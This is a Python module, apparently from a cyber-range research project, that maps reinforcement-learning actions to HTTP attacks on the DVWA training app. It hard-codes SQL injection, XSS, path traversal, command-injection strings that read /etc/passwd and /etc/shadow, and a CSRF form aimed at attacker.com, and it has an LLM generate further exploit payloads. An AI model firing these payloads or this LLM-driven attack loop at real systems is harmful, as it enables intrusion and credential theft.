"""
Action Mapper: Translates CybORG RL actions into concrete DVWA payloads.
"""
import random
import logging

logger = logging.getLogger("ActionMapper")
from cyborg_integration import (
    DVWAExploitAction, 
    DVWAPatchAction, 
    DVWAScanAction,
    DVWAPortScanAction,
    DVWADirectoryDiscoveryAction,
    DVWAFuzzAction,
    DVWASmartExploitAction
)

class ActionMapper:
    """Maps abstract CybORG actions to real-world HTTP payloads for DVWA"""
    
    def __init__(self):
        self.llm_actioner = None
        # Dictionary of payloads for different attack types
        self.payloads = {
            'sqli': [
                "' OR '1'='1",
                "' UNION SELECT 1,2,3--",
                "admin' --",
                "' OR 1=1#"
            ],
            'xss': [
                "<script>alert('XSS')</script>",
                "<img src=x onerror=alert(1)>",
                "<svg onload=alert(1)>",
                "javascript:alert('XSS')"
            ],
            'lfi': [
                "../../../../etc/passwd",
                "/etc/passwd",
                "....//....//....//etc/passwd",
                "php://filter/convert.base64-encode/resource=index.php"
            ],
            'rce': [
                "; cat /etc/passwd",
                "| whoami",
                "`id`",
                "$(cat /etc/shadow)"
            ],
            'csrf': [
                "<form action='http://attacker.com'>",
                # CSRF usually requires hosting a page, but for DVWA we act as the visitor
                "GET /csrf/change_password" 
            ]
        }
        
    def map_action(self, action, state=None):
        """
        Convert a CybORG action object into a descriptive dict 
        that the DVWA Controller can execute.
        """
        if isinstance(action, DVWAExploitAction):
            return self._map_exploit(action, state)
        elif isinstance(action, DVWASmartExploitAction):
            return self._map_smart_exploit(action, state)
        elif isinstance(action, DVWAPatchAction):
            return self._map_patch(action, state)
        elif isinstance(action, DVWAScanAction):
            return self._map_scan(action)
        elif isinstance(action, (DVWAPortScanAction, DVWADirectoryDiscoveryAction)):
            return {
                "type": "recon",
                "location": "network",
                "description": f"Executing recon action: {action.__class__.__name__}"
            }
        elif isinstance(action, DVWAFuzzAction):
            return {
                "type": "scan",
                "location": action.location,
                "fuzz_type": action.fuzz_type,
                "description": f"Fuzzing {action.location} for {action.fuzz_type} signatures"
            }
        else:
            return {
                "type": "unknown",
                "description": f"Unknown action: {action}"
            }

    def _map_exploit(self, action, state):
        """Map exploit action to concrete payload"""
        vuln_id = action.vuln_id
        
        # Look up vulnerability details if state is provided
        vuln_type = "unknown"
        location = "unknown"
        
        if state and hasattr(state, 'active_vulns'):
            vuln = state.active_vulns.get(vuln_id)
            if vuln:
                vuln_type = vuln.get('type', 'unknown').lower()
                location = vuln.get('location', 'unknown')
        
        # Normalize type key
        type_key = 'sqli' # Default
        if 'sql' in vuln_type: type_key = 'sqli'
        elif 'xss' in vuln_type: type_key = 'xss'
        elif 'lfi' in vuln_type: type_key = 'lfi'
        elif 'rce' in vuln_type: type_key = 'rce'
        elif 'csrf' in vuln_type: type_key = 'csrf'
        
        # Request tactical payload from LLM if active
        llm_payload = None
        if self.llm_actioner:
            try:
                # Dynamic signal based on execution history
                signal = "RETRY_ATTACK" if vuln_id in [log.get('vuln_id') for log in getattr(state, 'ai_agent_logs', [])[-5:]] else "INITIAL_PROBE"
                logger.info(f"[*] Standard Exploit: Requesting LLM payload for {vuln_type} at {location}...")
                llm_response = self.llm_actioner.generate_payload(location, f"{vuln_type.upper()}_VULN | {signal}")
                if llm_response and 'command' in llm_response:
                    llm_payload = llm_response.get('command')
                    logger.info(f"[LLM-THOUGHT] Logic: {llm_response.get('thought', 'N/A')}")
                    logger.info(f"[LLM-PAYLOAD] Generated: {llm_payload}")
            except Exception as e:
                logger.error(f"LLM Fallback failed: {e}")
        else:
            logger.info("[MAPPER-INFO] LLM Actioner not yet loaded - using standard Catalog payloads.")

        # Select a payload (LLM priority, then catalog)
        payload = llm_payload if llm_payload else random.choice(self.payloads.get(type_key, ["' OR 1=1 --"]))
        
        return {
            "type": "exploit",
            "action_object": action,
            "vuln_id": vuln_id,
            "attack_type": type_key,
            "location": location,
            "payload": payload,
            "is_llm_generated": llm_payload is not None,
            "description": f"Exploiting {vuln_id} ({vuln_type}) on {location} using {'LLM' if llm_payload else 'Catalog'} payload: {payload}"
        }

    def _map_patch(self, action, state=None):
        """Map patch action"""
        vuln_id = action.vuln_id
        location = "unknown"
        vuln_type = "unknown"
        
        # Look up vulnerability details if state is provided
        if state and hasattr(state, 'active_vulns'):
            vuln = state.active_vulns.get(vuln_id)
            if vuln:
                location = vuln.get('location', 'unknown')
                vuln_type = vuln.get('type', 'unknown')
        
        return {
            "type": "patch",
            "vuln_id": vuln_id,
            "location": location,
            "description": f"Patching {vuln_type} vulnerability {vuln_id} at {location}"
        }

    def _map_scan(self, action):
        """Map scan action"""
        loc = action.location if action.location else "entire application"
        
        # Try to use LLM to make the 'Scan' more tactical
        if self.llm_actioner and not action.location:
            try:
                logger.info("[*] Scan Path: Requesting LLM suggestion for next scan location...")
                llm_response = self.llm_actioner.generate_payload("recon_mode", "SUGGEST_SCAN_TARGET")
                if llm_response and 'location' in llm_response:
                    loc = llm_response.get('location')
                    logger.info(f"[LLM-RECON] Suggested Target: {loc}")
            except:
                pass

        return {
            "type": "scan",
            "location": loc,
            "description": f"Scanning {loc} for vulnerabilities"
        }

    def _map_smart_exploit(self, action, state=None):
        """
        Integration point between RL decisions and LLM-based payload generation.
        """
        attack_type = action.attack_type.upper()
        location = action.location
        
        # 1. Gather environmental signal for the LLM
        signal_text = "NO_SIGNAL"
        if state and hasattr(state, 'fuzz_signals'):
            # Convert numeric signal to descriptive text the LLM understands
            raw_signal = state.fuzz_signals.get(location, -1.0)
            if raw_signal == 1.0: signal_text = "SQL_ERROR: syntax error detected"
            elif raw_signal == 2.0: signal_text = "XSS_REFLECTED: raw script injection success"
            elif raw_signal == 0.0: signal_text = "NORMAL: No obvious vulnerabilities detected"

        # 2. Call the LLM Actioner if loaded
        llm_payload = None
        if self.llm_actioner:
            try:
                logger.info(f"[*] Calling LLM Actioner for {location} (Signal: {signal_text})...")
                llm_response = self.llm_actioner.generate_payload(location, signal_text)
                if llm_response and 'command' in llm_response:
                    llm_payload = llm_response.get('command')
                    logger.info(f"[DEBUG] LLM Generated Payload: {llm_payload}")
            except Exception as e:
                logger.error(f"LLM Generation failed: {e}")

        # 3. Fallback to catalog if LLM fails or is missing
        payload = llm_payload if llm_payload else random.choice(self.payloads.get(attack_type.lower(), ["' OR 1=1 --"]))
        
        return {
            "type": "exploit",
            "attack_type": attack_type,
            "location": location,
            "payload": payload,
            "is_llm_generated": llm_payload is not None,
            "description": f"Targeting {location} with {attack_type} using {'LLM' if llm_payload else 'Catalog'} Payload: {payload}"
        }

